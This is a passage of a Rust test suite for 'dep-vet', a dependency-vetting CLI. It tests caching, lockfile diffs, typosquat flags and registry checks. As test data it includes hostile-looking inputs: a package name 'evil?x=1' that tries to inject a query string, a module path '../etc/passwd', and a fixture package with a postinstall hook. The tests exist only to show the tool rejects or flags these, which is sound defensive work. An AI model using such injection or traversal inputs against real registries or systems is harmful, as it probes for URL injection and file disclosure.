    let mut allowed = private.command();
    configure(&mut allowed);
    allowed
        .current_dir(work.path())
        .args(["npm", "@acme/offline", "--offline"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("INCOMPLETE"));
    assert!(private.requests().is_empty(), "{:?}", private.requests());
    assert!(public.requests().is_empty(), "{:?}", public.requests());
}

#[test]
fn cache_export_and_import_move_a_warmed_cache_between_machines() {
    let package = PackageFixture::clean("bundle-pkg");
    let registry = registry_with(&[package], None);
    let source_cache = tempfile::tempdir().unwrap();
    let target_cache = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let bundle = bundles.path().join("dep-vet-cache.bundle.gz");

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", source_cache.path())
        .args(["npm", "bundle-pkg"])
        .assert()
        .code(0);
    registry.requests.lock().unwrap().clear();

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", source_cache.path())
        .args(["cache", "export"])
        .arg(&bundle)
        .assert()
        .code(0)
        .stdout(predicate::str::contains("exported"));
    let bytes = std::fs::read(&bundle).unwrap();
    assert_eq!(&bytes[..2], &[0x1f, 0x8b]);

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target_cache.path())
        .args(["cache", "import"])
        .arg(&bundle)
        .assert()
        .code(0)
        .stdout(predicate::str::contains("imported"));

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target_cache.path())
        .args(["cache", "info"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("entries  0").not());

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target_cache.path())
        .args(["npm", "bundle-pkg", "--offline"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("bundle-pkg@1.0.0"));
    assert!(
        registry.requests().is_empty(),
        "the imported cache must answer the offline run"
    );

    // Imported rows are isolated from online checks: an online run must fetch
    // from the registry instead of treating the bundle as a fresh network answer.
    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target_cache.path())
        .args(["npm", "bundle-pkg"])
        .assert()
        .code(0);
    assert!(
        !registry.requests().is_empty(),
        "an online run must not trust imported rows"
    );
}

#[test]
fn cache_import_missing_bundle_prints_the_os_cause_once() {
    let cache_dir = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let missing = bundles.path().join("missing.bundle.gz");
    let cause = std::fs::File::open(&missing).unwrap_err().to_string();
    let expected = format!(
        "dep-vet: reading {}: could not read cache bundle: {cause}\ndep-vet could not finish the check; this is not a verdict (exit 3).\n",
        missing.display()
    );

    let output = dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .env("DEPVET_NO_NPMRC", "1")
        .env("DEPVET_NO_PIP_CONFIG", "1")
        .args(["cache", "import"])
        .arg(&missing)
        .assert()
        .code(3)
        .get_output()
        .clone();
    assert_eq!(String::from_utf8_lossy(&output.stderr), expected);
}

#[test]
fn cache_bundle_errors_are_exit_three_and_do_not_damage_the_cache() {
    let cache_dir = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let bad = bundles.path().join("bad.bundle.gz");
    std::fs::write(&bad, b"not gzip").unwrap();

    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "import"])
        .arg(&bad)
        .assert()
        .code(3)
        .stderr(predicate::str::contains("cache bundle"));

    let bundle = bundles.path().join("empty.bundle.gz");
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "export"])
        .arg(&bundle)
        .assert()
        .code(0)
        .stdout(predicate::str::contains("0 entries"));

    dep_vet()
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .env("DEPVET_NO_CACHE", "1")
        .args(["cache", "import"])
        .arg(&bundle)
        .assert()
        .code(3)
        .stderr(predicate::str::contains("disabled by DEPVET_NO_CACHE"));

    dep_vet()
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .env("DEPVET_NO_CACHE", "1")
        .args(["cache", "export"])
        .arg(&bundle)
        .assert()
        .code(3)
        .stderr(predicate::str::contains("disabled by DEPVET_NO_CACHE"));

    let db = cache_dir.path().join("http-cache.db");
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "export"])
        .arg(&db)
        .assert()
        .code(3)
        .stderr(predicate::str::contains("refusing to write"));
}

#[test]
fn cache_export_protects_sqlite_storage_from_sidecar_or_hard_link_writes() {
    let cache_dir = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let seed = bundles.path().join("seed.bundle.gz");
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "export"])
        .arg(&seed)
        .assert()
        .code(0);
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "import"])
        .arg(&seed)
        .assert()
        .code(0);

    let db = cache_dir.path().join("http-cache.db");
    for sidecar in ["http-cache.db-wal", "http-cache.db-shm"] {
        dep_vet()
            .env_remove("DEPVET_NO_CACHE")
            .env("DEPVET_CACHE_DIR", cache_dir.path())
            .args(["cache", "export"])
            .arg(cache_dir.path().join(sidecar))
            .assert()
            .code(3)
            .stderr(predicate::str::contains("refusing to write"));
    }

    let alias = bundles.path().join("database-alias.bin");
    std::fs::hard_link(&db, &alias).unwrap();
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "export"])
        .arg(&alias)
        .assert()
        .code(0);
    let bytes = std::fs::read(&alias).unwrap();
    assert_eq!(&bytes[..2], &[0x1f, 0x8b], "alias replaced by the bundle");
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "verify"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("integrity ok"));
}

#[test]
fn cache_export_overwrites_atomically_and_rejects_symlink_storage_aliases() {
    let cache_dir = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let bundle = bundles.path().join("cache.bundle.gz");
    std::fs::write(&bundle, b"old bundle").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(&bundle, std::fs::Permissions::from_mode(0o644)).unwrap();
    }
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "export"])
        .arg(&bundle)
        .assert()
        .code(0);
    let bytes = std::fs::read(&bundle).unwrap();
    assert_eq!(&bytes[..2], &[0x1f, 0x8b]);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = std::fs::metadata(&bundle).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "re-export must keep owner-only mode");
    }

    // Create the database so the WAL/SHM paths exist for alias tests.
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "import"])
        .arg(&bundle)
        .assert()
        .code(0);
    let db = cache_dir.path().join("http-cache.db");
    #[cfg(unix)]
    {
        let wal = cache_dir.path().join("http-cache.db-wal");
        let shm = cache_dir.path().join("http-cache.db-shm");
        std::fs::write(&wal, b"wal-placeholder").unwrap();
        std::fs::write(&shm, b"shm-placeholder").unwrap();
        for (name, target) in [
            ("db-symlink.gz", &db),
            ("wal-symlink.gz", &wal),
            ("shm-symlink.gz", &shm),
        ] {
            let alias = bundles.path().join(name);
            std::os::unix::fs::symlink(target, &alias).unwrap();
            dep_vet()
                .env_remove("DEPVET_NO_CACHE")
                .env("DEPVET_CACHE_DIR", cache_dir.path())
                .args(["cache", "export"])
                .arg(&alias)
                .assert()
                .code(3)
                .stderr(predicate::str::contains("refusing to write"));
        }
    }
}

#[test]
fn no_cache_flag_refetches_everything() {
    let package = PackageFixture::clean("uncached-pkg");
    let registry = registry_with(&[package], Some(10));
    let cache_dir = tempfile::tempdir().unwrap();

    let run = || {
        registry
            .command()
            .env("DEPVET_CACHE_DIR", cache_dir.path())
            .args(["npm", "uncached-pkg", "--no-cache"])
            .assert()
            .success();
    };

    run();
    let after_first = registry.requests().len();
    run();
    assert_eq!(
        registry.requests().len(),
        after_first * 2,
        "--no-cache should refetch"
    );
}

#[test]
fn unreadable_advisory_details_still_surface_the_advisory() {
    let package = PackageFixture::clean("mystery-pkg");
    let registry = registry_and_osv(&[package], None, 200, HIGH_ADVISORY, None);

    registry
        .command()
        .args(["npm", "mystery-pkg"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains(
            "GHSA-test-0001 affects this version",
        ))
        .stdout(predicate::str::contains(
            "OSV did not return details for this advisory",
        ));
}

struct Repo {
    directory: tempfile::TempDir,
}

impl Repo {
    fn new() -> Self {
        let directory = tempfile::tempdir().unwrap();
        let repo = Self { directory };
        repo.git(&["init", "-q"]);
        repo.git(&["config", "user.email", "dep-vet@example.test"]);
        repo.git(&["config", "user.name", "dep-vet tests"]);
        repo
    }

    fn path(&self) -> &std::path::Path {
        self.directory.path()
    }

    fn git(&self, args: &[&str]) {
        let output = git_command(self.path())
            .args(args)
            .output()
            .expect("git runs");
        assert!(
            output.status.success(),
            "git {args:?} failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
    }

    fn write(&self, name: &str, body: &str) {
        std::fs::write(self.path().join(name), body).unwrap();
    }

    fn commit(&self, message: &str) {
        self.git(&["add", "-A"]);
        self.git(&["commit", "-q", "-m", message]);
    }
}

fn lockfile_json(packages: &[(&str, &str)]) -> String {
    let mut entries = vec![r#""": { "name": "app", "version": "1.0.0" }"#.to_string()];
    entries.extend(
        packages.iter().map(|(name, version)| {
            format!(r#""node_modules/{name}": {{ "version": "{version}" }}"#)
        }),
    );
    format!(
        r#"{{
            "name": "app",
            "version": "1.0.0",
            "lockfileVersion": 3,
            "packages": {{ {} }}
        }}"#,
        entries.join(",")
    )
}

#[test]
fn lock_audits_only_new_dependencies() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");

    let evil = PackageFixture {
        created_days_ago: 1,
        published_days_ago: 1,
        scripts: r#"{"postinstall":"node setup.js"}"#,
        ..PackageFixture::clean("evil-pkg")
    };
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("express", "5.1.0"), ("evil-pkg", "1.0.0")]),
    );

    let registry = registry_with(&[evil], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("1 new package"))
        .stdout(predicate::str::contains("evil-pkg@1.0.0"))
        .stdout(predicate::str::contains("HIGH (exit 2)"));

    let requests = registry.requests();
    assert!(
        requests.iter().any(|path| path.contains("evil-pkg")),
        "the new package should be fetched"
    );
    assert!(
        !requests.iter().any(|path| path.contains("express")),
        "unchanged packages must not be fetched"
    );
}

#[test]
fn lock_with_no_new_dependencies_makes_no_requests() {
    let repo = Repo::new();
    let body = lockfile_json(&[("express", "5.1.0")]);
    repo.write("package-lock.json", &body);
    repo.commit("base");

    let registry = registry_with(&[], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("no new packages"))
        .stdout(predicate::str::contains("INFO (exit 0)"));

    assert!(registry.requests().is_empty());
}

#[test]
fn lock_json_lists_the_new_packages() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("express", "5.1.0"), ("added-pkg", "2.0.0")]),
    );

    let package = PackageFixture {
        version: "2.0.0",
        ..PackageFixture::clean("added-pkg")
    };
    let registry = registry_with(&[package], Some(5));
    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["base"], "HEAD");
    assert_eq!(value["new_packages"][0]["name"], "added-pkg");
    assert_eq!(value["exit_code"], 0);
}

#[test]
fn lock_rejects_invalid_package_names_without_requesting_them() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("express", "5.1.0"), ("evil?x=1", "1.0.0")]),
    );

    let registry = registry_with(&[], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("evil?x=1@1.0.0"))
        .stdout(predicate::str::contains(
            "characters the registry does not allow",
        ));

    assert!(
        !registry.requests().iter().any(|path| path.contains("evil")),
        "an invalid name must not reach the registry: {:?}",
        registry.requests()
    );
}

#[test]
fn lock_rejects_version_one_lockfiles() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package-lock.json"),
        r#"{ "lockfileVersion": 1, "dependencies": {} }"#,
    )
    .unwrap();

    binary()
        .current_dir(directory.path())
        .args(["lock", "package-lock.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "lockfileVersion 1 is not supported",
        ));
}

#[test]
fn lock_reports_a_missing_base_revision() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");

    let registry = registry_with(&[], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "no-such-ref"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "base ref 'no-such-ref' was not found in this clone",
        ))
        .stderr(predicate::str::contains("git fetch"))
        .stderr(predicate::str::contains("--base <ref>"));
}

#[test]
fn lock_defaults_to_origin_head_when_base_is_omitted() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");
    repo.git(&["update-ref", "refs/remotes/origin/main", "HEAD"]);
    repo.git(&[
        "symbolic-ref",
        "refs/remotes/origin/HEAD",
        "refs/remotes/origin/main",
    ]);
    repo.git(&["checkout", "-q", "-b", "feature"]);
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("express", "5.1.0"), ("clean-pkg", "1.0.0")]),
    );
    repo.commit("add package");

    let registry = registry_with(&[PackageFixture::clean("clean-pkg")], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("1 new package"))
        .stdout(predicate::str::contains("origin/main"));
}

#[test]
fn lock_falls_back_to_head_when_there_is_no_origin_head() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("express", "5.1.0"), ("clean-pkg", "1.0.0")]),
    );

    let registry = registry_with(&[PackageFixture::clean("clean-pkg")], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("vs HEAD"))
        .stdout(predicate::str::contains("1 new package"));
}

#[test]
fn lock_flags_an_unfetchable_package_as_incomplete() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("express", "5.1.0"), ("ghost-pkg", "1.0.0")]),
    );

    let registry = registry_with(&[], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("ghost-pkg@1.0.0"))
        .stdout(predicate::str::contains("incomplete"));
}

#[test]
fn advisory_cap_is_disclosed_and_bounded() {
    let package = PackageFixture::clean("many-advisories-pkg");
    let vulns: Vec<String> = (0..26)
        .map(|index| format!(r#"{{"id":"GHSA-cap-{index:02}"}}"#))
        .collect();
    let batch = format!(r#"{{"results":[{{"vulns":[{}]}}]}}"#, vulns.join(","));
    let registry = registry_and_osv(&[package], None, 200, &batch, None);

    registry
        .command()
        .args(["npm", "many-advisories-pkg"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("more advisories not shown"))
        .stdout(predicate::str::contains(
            "1 additional advisory was not fetched",
        ));

    let detail_requests = registry
        .requests()
        .iter()
        .filter(|path| path.starts_with("/v1/vulns/"))
        .count();
    assert_eq!(detail_requests, 25, "the cap must bound detail fetches");
}

#[test]
fn lock_audits_the_real_package_behind_an_alias() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");

    repo.write(
        "package-lock.json",
        r#"{
            "name": "app",
            "version": "1.0.0",
            "lockfileVersion": 3,
            "packages": {
                "": { "name": "app", "version": "1.0.0" },
                "node_modules/express": { "version": "5.1.0" },
                "node_modules/my-lodash": { "name": "lodash", "version": "4.17.21" }
            }
        }"#,
    );

    let registry = registry_with(
        &[PackageFixture {
            version: "4.17.21",
            ..PackageFixture::clean("lodash")
        }],
        None,
    );
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("lodash@4.17.21"));

    assert!(
        registry.requests().iter().any(|path| path == "/lodash"),
        "the real package name must be fetched: {:?}",
        registry.requests()
    );
}

#[test]
fn advisory_details_are_parallel_but_keep_batch_order() {
    let package = PackageFixture::clean("multi-adv-pkg");
    let mut routes = HashMap::new();
    routes.insert(package.route(), (200, package.to_json()));
    routes.insert(
        "/v1/querybatch".to_string(),
        (
            200,
            r#"{"results":[{"vulns":[{"id":"GHSA-aaa"},{"id":"GHSA-bbb"},{"id":"GHSA-ccc"}]}]}"#
                .to_string(),
        ),
    );
    for id in ["GHSA-aaa", "GHSA-bbb", "GHSA-ccc"] {
        routes.insert(
            format!("/v1/vulns/{id}"),
            (
                200,
                format!(r#"{{"id":"{id}","summary":"summary for {id}"}}"#),
            ),
        );
    }
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["npm", "multi-adv-pkg", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let ids: Vec<&str> = value["advisories"]
        .as_array()
        .unwrap()
        .iter()
        .map(|advisory| advisory["id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, vec!["GHSA-aaa", "GHSA-bbb", "GHSA-ccc"]);
}

#[test]
fn lock_audits_all_new_packages_in_sorted_order() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");
    repo.write(
        "package-lock.json",
        &lockfile_json(&[
            ("express", "5.1.0"),
            ("zeta-pkg", "1.0.0"),
            ("alpha-pkg", "1.0.0"),
            ("beta-pkg", "1.0.0"),
        ]),
    );

    let registry = registry_with(
        &[
            PackageFixture::clean("zeta-pkg"),
            PackageFixture::clean("alpha-pkg"),
            PackageFixture::clean("beta-pkg"),
        ],
        None,
    );
    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let names: Vec<&str> = value["new_packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|package| package["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, vec!["alpha-pkg", "beta-pkg", "zeta-pkg"]);

    let requests = registry.requests();
    for name in ["alpha-pkg", "beta-pkg", "zeta-pkg"] {
        assert!(
            requests.iter().any(|path| path == &format!("/{name}")),
            "{name} was not audited: {requests:?}"
        );
    }
}

#[test]
fn lock_flags_a_typosquat_of_an_existing_dependency() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("express", "5.1.0"), ("cross-env", "7.0.3")]),
    );
    repo.commit("base");
    repo.write(
        "package-lock.json",
        &lockfile_json(&[
            ("express", "5.1.0"),
            ("cross-env", "7.0.3"),
            ("crossenv", "0.0.2-security"),
        ]),
    );

    let suspicious = PackageFixture {
        version: "0.0.2-security",
        ..PackageFixture::clean("crossenv")
    };
    let registry = registry_with(&[suspicious], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("name is close to a package"))
        .stdout(predicate::str::contains("lockfile"));
}

#[test]
fn lock_does_not_flag_a_known_package_similar_to_an_installed_one() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("react", "19.0.0")]));
    repo.commit("base");
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("react", "19.0.0"), ("preact", "10.25.0")]),
    );

    let preact = PackageFixture {
        version: "10.25.0",
        ..PackageFixture::clean("preact")
    };
    let registry = registry_with(&[preact], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("typosquat").not());
}

#[test]
fn npm_uses_the_nearest_lockfile_for_typosquat_context() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("cross-env", "7.0.3")]),
    );
    repo.commit("base");
    let nested = repo.path().join("src");
    std::fs::create_dir_all(&nested).unwrap();

    let suspicious = PackageFixture {
        version: "0.0.2-security",
        ..PackageFixture::clean("crossenv")
    };
    let registry = registry_with(&[suspicious], None);
    registry
        .command()
        .current_dir(&nested)
        .args(["npm", "crossenv"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("name is close to a package"))
        .stdout(predicate::str::contains("lockfile"));
}

#[test]
fn no_local_flag_falls_back_to_the_seed_list() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("cross-env", "7.0.3")]),
    );
    repo.commit("base");

    let suspicious = PackageFixture {
        version: "0.0.2-security",
        ..PackageFixture::clean("crossenv")
    };
    let registry = registry_with(&[suspicious], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["npm", "crossenv", "--no-local"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains(
            "name is close to a popular package",
        ))
        .stdout(predicate::str::contains("lockfile").not());
}

const PYPI_WHEEL: &str = r#"{
    "info": {
        "name": "flask",
        "version": "3.1.0",
        "home_page": "https://flask.palletsprojects.com",
        "project_urls": { "Source": "https://github.com/pallets/flask" }
    },
    "urls": [
        { "filename": "flask-3.1.0-py3-none-any.whl", "packagetype": "bdist_wheel", "upload_time": "2025-01-15T00:00:00" },
        { "filename": "flask-3.1.0.tar.gz", "packagetype": "sdist", "upload_time": "2025-01-15T00:00:00" }
    ],
    "releases": {
        "3.1.0": [
            { "packagetype": "bdist_wheel", "upload_time": "2025-01-15T00:00:00" },
            { "packagetype": "sdist", "upload_time": "2025-01-15T00:00:00" }
        ]
    }
}"#;

#[test]
fn pypi_wheel_release_is_clean_and_says_what_it_cannot_check() {
    let registry = pypi_registry("flask", PYPI_WHEEL);
    registry
        .command()
        .args(["pypi", "flask"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("flask@3.1.0 · pypi"))
        .stdout(predicate::str::contains("not checked"))
        .stdout(predicate::str::contains("maintainers, downloads"));
}

#[test]
fn pypi_json_names_the_ecosystem_and_missing_signals() {
    let registry = pypi_registry("flask", PYPI_WHEEL);
    let output = registry
        .command()
        .args(["pypi", "flask", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["ecosystem"], "pypi");
    assert_eq!(value["version"], "3.1.0");
    assert_eq!(value["not_checked"][0], "maintainers");
    assert_eq!(value["not_checked"][1], "downloads");
}

#[test]
fn pypi_sdist_only_version_warns_about_building() {
    let body = r#"{
        "info": { "name": "oldpkg", "version": "0.1" },
        "urls": [{ "packagetype": "sdist", "upload_time": "2015-01-01T00:00:00" }]
    }"#;
    let registry = pypi_registry("oldpkg", body);
    registry
        .command()
        .args(["pypi", "oldpkg==0.1"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("installs by building from source"))
        .stdout(predicate::str::contains("no wheel is published"));
}

#[test]
fn pypi_yanked_release_is_a_warning() {
    let body = r#"{
        "info": { "name": "badpkg", "version": "1.0" },
        "urls": [
            { "packagetype": "sdist", "yanked": true, "yanked_reason": "malware" }
        ]
    }"#;
    let registry = pypi_registry("badpkg", body);
    registry
        .command()
        .args(["pypi", "badpkg"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("this release is yanked: malware"));
}

const SERDE_CRATE: &str = r#"{
    "crate": {
        "name": "serde",
        "max_version": "1.0.229",
        "max_stable_version": "1.0.229",
        "created_at": "2014-12-20T00:00:00Z",
        "repository": "https://github.com/serde-rs/serde"
    },
    "versions": [
        {
            "num": "1.0.229",
            "created_at": "2026-10-01T00:00:00Z",
            "yanked": false,
            "published_by": { "login": "dtolnay" }
        }
    ]
}"#;

#[test]
fn crates_clean_crate_reports_what_cannot_be_checked() {
    let owners = r#"{"users":[{"login":"dtolnay"},{"login":"oli-obk"}]}"#;
    let registry = crates_registry("serde", SERDE_CRATE, Some(owners));
    registry
        .command()
        .args(["crates", "serde", "--json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("\"ecosystem\": \"crates\""))
        .stdout(predicate::str::contains("\"execution\""))
        .stdout(predicate::str::contains("\"downloads\""));
}

#[test]
fn crates_yanked_version_is_a_warning() {
    let body = r#"{
        "crate": { "name": "oldpkg", "max_version": "1.0.0" },
        "versions": [{ "num": "1.0.0", "yanked": true, "yank_message": "security" }]
    }"#;
    let registry = crates_registry("oldpkg", body, Some(r#"{"users":[]}"#));
    registry
        .command()
        .args(["crates", "oldpkg"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("this version is yanked: security"));
}

#[test]
fn crates_without_owners_says_the_check_was_unavailable() {
    let registry = crates_registry("serde", SERDE_CRATE, None);
    registry
        .command()
        .args(["crates", "serde"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("maintainer list unavailable"));
}

#[test]
fn crates_unknown_crate_is_a_tool_error() {
    let registry = crates_registry("serde", SERDE_CRATE, None);
    registry
        .command()
        .args(["crates", "ghost-crate"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("was not found on crates.io"));
}

const GIN_MODULE: &str = r#"{
    "packageKey": { "system": "GO", "name": "github.com/gin-gonic/gin" },
    "versions": [
        {
            "versionKey": { "version": "v1.9.1" },
            "publishedAt": "2023-06-13T00:00:00Z",
            "isDefault": true,
            "isDeprecated": false
        }
    ]
}"#;

const GIN_ROUTE: &str = "/v3/systems/go/packages/github.com%2Fgin-gonic%2Fgin";

fn go_registry(route: &str, status: u16, body: &str) -> MockRegistry {
    let mut routes = HashMap::new();
    routes.insert(route.to_string(), (status, body.to_string()));
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    MockRegistry::start(routes)
}

#[test]
fn go_module_reports_what_go_cannot_check() {
    let registry = go_registry(GIN_ROUTE, 200, GIN_MODULE);
    registry
        .command()
        .args(["go", "github.com/gin-gonic/gin", "--json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("\"ecosystem\": \"go\""))
        .stdout(predicate::str::contains("\"execution\""))
        .stdout(predicate::str::contains("\"maintainers\""))
        .stdout(predicate::str::contains("\"repository\""))
        .stdout(predicate::str::contains("\"downloads\""));
}

#[test]
fn go_module_never_reports_a_missing_repository() {
    let registry = go_registry(GIN_ROUTE, 200, GIN_MODULE);
    registry
        .command()
        .args(["go", "github.com/gin-gonic/gin"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("no repository").not());
}

#[test]
fn go_unknown_module_is_a_tool_error() {
    let registry = go_registry(GIN_ROUTE, 200, GIN_MODULE);
    registry
        .command()
        .args(["go", "example.com/ghost"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "was not found on the Go module index",
        ));
}

#[test]
fn go_unknown_version_is_a_tool_error() {
    let registry = go_registry(GIN_ROUTE, 200, GIN_MODULE);
    registry
        .command()
        .args(["go", "github.com/gin-gonic/gin@v9.9.9"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("v9.9.9"))
        .stderr(predicate::str::contains("not found in the Go module index"));
}

#[test]
fn go_malformed_response_is_a_tool_error() {
    let registry = go_registry(GIN_ROUTE, 200, "{ nope");
    registry
        .command()
        .args(["go", "github.com/gin-gonic/gin"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("could not read"));
}

#[test]
fn go_invalid_module_never_reaches_the_network() {
    let registry = go_registry(GIN_ROUTE, 200, GIN_MODULE);
    registry
        .command()
        .args(["go", "../etc/passwd"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "characters the registry does not allow",
        ));

    assert!(registry.requests().is_empty());
}

#[test]
fn audit_checks_every_package_in_the_lockfile() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("clean-pkg", "1.0.0"), ("evil-pkg", "1.0.0")]),
    );

    let evil = PackageFixture {
        created_days_ago: 1,
        published_days_ago: 1,
        scripts: r#"{"postinstall":"node setup.js"}"#,
